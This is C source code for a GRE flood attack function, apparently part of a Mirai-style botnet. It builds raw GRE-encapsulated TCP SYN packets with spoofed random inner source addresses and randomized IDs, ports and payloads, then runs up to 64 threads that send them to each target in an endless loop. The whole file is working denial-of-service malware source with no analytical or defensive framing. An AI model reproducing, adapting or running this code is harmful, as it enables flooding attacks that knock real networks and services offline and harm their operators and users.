#define _GNU_SOURCE

#ifdef DEBUG
#include <stdio.h>
#endif
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <linux/ip.h>
#include <linux/udp.h>
#include <linux/tcp.h>
#include <string.h>
#include <errno.h>
#include <pthread.h>

#include "includes.h"
#include "attack.h"
#include "checksum.h"
#include "rand.h"
#include "protocol.h"

#define GRE_MAX_THREADS 64

struct gre_thread_data {
    int fd;
    struct sockaddr_in target;
    char *pkt;
    int pkt_len;
    BOOL rand_payload;
    uint16_t data_len;
};

static void *gre_send_thread(void *arg)
{
    struct gre_thread_data *data = (struct gre_thread_data *)arg;

    while (TRUE)
    {
        char pkt_copy[1514];
        memcpy(pkt_copy, data->pkt, data->pkt_len);

        struct iphdr *iph = (struct iphdr *)pkt_copy;
        struct grehdr *greh = (struct grehdr *)(iph + 1);
        struct iphdr *inner_iph = (struct iphdr *)(greh + 1);

        /* Randomize outer IP fields */
        iph->id = rand_next() & 0xffff;
        iph->check = 0;
        iph->check = checksum_generic((uint16_t *)iph, sizeof(struct iphdr));

        /* Randomize inner IP fields */
        inner_iph->id = rand_next() & 0xffff;
        inner_iph->saddr = rand_next();
        inner_iph->check = 0;
        inner_iph->check = checksum_generic((uint16_t *)inner_iph, sizeof(struct iphdr));

        /* Randomize inner TCP/UDP */
        if (inner_iph->protocol == IPPROTO_TCP)
        {
            struct tcphdr *inner_tcph = (struct tcphdr *)(inner_iph + 1);
            inner_tcph->source = rand_next() & 0xffff;
            inner_tcph->seq = rand_next();
            inner_tcph->check = 0;
            inner_tcph->check = checksum_tcpudp(inner_iph, inner_tcph, htons(sizeof(struct tcphdr) + data->data_len), sizeof(struct tcphdr) + data->data_len);
        }
        else if (inner_iph->protocol == IPPROTO_UDP)
        {
            struct udphdr *inner_udph = (struct udphdr *)(inner_iph + 1);
            inner_udph->source = rand_next() & 0xffff;
            inner_udph->check = 0;
            inner_udph->check = checksum_tcpudp(inner_iph, inner_udph, htons(sizeof(struct udphdr) + data->data_len), sizeof(struct udphdr) + data->data_len);
        }

        /* Randomize payload */
        if (data->rand_payload)
        {
            char *payload = (char *)(inner_iph + 1) + (inner_iph->protocol == IPPROTO_TCP ? sizeof(struct tcphdr) : sizeof(struct udphdr));
            rand_str((unsigned char *)payload, data->data_len);
        }

        sendto(data->fd, pkt_copy, data->pkt_len, MSG_NOSIGNAL,
               (struct sockaddr *)&data->target, sizeof(struct sockaddr_in));
    }

    return NULL;
}

void attack_gre_flood(uint8_t targs_len, struct attack_target *targs, uint8_t opts_len, struct attack_option *opts)
{
    int i, fd;
    uint8_t ip_tos = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TOS, 0);
    uint16_t ip_ident = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_IDENT, 0xffff);
    uint8_t ip_ttl = attack_get_opt_int(opts_len, opts, ATK_OPT_IP_TTL, 64);
    port_t sport = attack_get_opt_int(opts_len, opts, ATK_OPT_SPORT, 0xffff);
    port_t dport = attack_get_opt_int(opts_len, opts, ATK_OPT_DPORT, 80);
    uint16_t data_len = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_SIZE, 512);
    BOOL data_rand = attack_get_opt_int(opts_len, opts, ATK_OPT_PAYLOAD_RAND, TRUE);
    uint32_t source_ip = attack_get_opt_ip(opts_len, opts, ATK_OPT_SOURCE, LOCAL_ADDR);
    int num_threads = attack_get_opt_int(opts_len, opts, ATK_OPT_THREADS, GRE_MAX_THREADS);

    if (num_threads > GRE_MAX_THREADS) num_threads = GRE_MAX_THREADS;
    if (num_threads <= 0) num_threads = 1;

    if ((fd = socket(AF_INET, SOCK_RAW, IPPROTO_GRE)) == -1)
    {
#ifdef DEBUG
        printf("[gre] Failed to create raw GRE socket\n");
#endif
        while (1) sleep(1);
        return;
    }

    i = 1;
    if (setsockopt(fd, IPPROTO_IP, IP_HDRINCL, &i, sizeof(int)) == -1)
    {
#ifdef DEBUG
        printf("[gre] Failed to set IP_HDRINCL\n");
#endif
        close(fd);
        while (1) sleep(1);
        return;
    }

    /* Build GRE packet for each target:
       Outer IP | GRE Header | Inner IP | Inner TCP/UDP | Payload */
    for (i = 0; i < targs_len; i++)
    {
        int inner_pkt_len = sizeof(struct iphdr) + sizeof(struct tcphdr) + data_len;
        int total_len = sizeof(struct iphdr) + sizeof(struct grehdr) + inner_pkt_len;

        char *pkt = calloc(1514, sizeof(char));
        struct iphdr *iph = (struct iphdr *)pkt;
        struct grehdr *greh = (struct grehdr *)(iph + 1);
        struct iphdr *inner_iph = (struct iphdr *)(greh + 1);
        struct tcphdr *inner_tcph = (struct tcphdr *)(inner_iph + 1);
        char *payload = (char *)(inner_tcph + 1);

        /* Outer IP header (GRE protocol = 47) */
        iph->version = 4;
        iph->ihl = 5;
        iph->tos = ip_tos;
        iph->tot_len = htons(total_len);
        iph->id = htons(ip_ident);
        iph->ttl = ip_ttl;
        iph->protocol = 47; /* IPPROTO_GRE */
        iph->saddr = source_ip;
        iph->daddr = targs[i].addr;

        /* GRE header - encapsulate Ethernet */
        greh->opts = 0;
        greh->protocol = htons(0x0800); /* IPv4 inside GRE */

        /* Inner IP header */
        inner_iph->version = 4;
        inner_iph->ihl = 5;
        inner_iph->tos = ip_tos;
        inner_iph->tot_len = htons(inner_pkt_len);
        inner_iph->ttl = ip_ttl;
        inner_iph->protocol = IPPROTO_TCP;
        inner_iph->saddr = rand_next();
        inner_iph->daddr = targs[i].addr;

        /* Inner TCP header */
        inner_tcph->source = htons(sport);
        inner_tcph->dest = htons(dport);
        inner_tcph->seq = rand_next();
        inner_tcph->doff = 5;
        inner_tcph->syn = TRUE;
        inner_tcph->window = rand_next() & 0xffff;

        /* Randomize payload */
        if (data_rand)
            rand_str((unsigned char *)payload, data_len);

        /* Launch threads */
        pthread_t threads[GRE_MAX_THREADS];
        struct gre_thread_data thread_data;

        thread_data.fd = fd;
        thread_data.target = targs[i].sock_addr;
        thread_data.pkt = pkt;
        thread_data.pkt_len = total_len;
        thread_data.rand_payload = data_rand;
        thread_data.data_len = data_len;

        int t;
        for (t = 0; t < num_threads; t++)
        {
            pthread_create(&threads[t], NULL, gre_send_thread, &thread_data);
        }

        for (t = 0; t < num_threads; t++)
        {
            pthread_join(threads[t], NULL);
        }

        free(pkt);
    }

    close(fd);
}
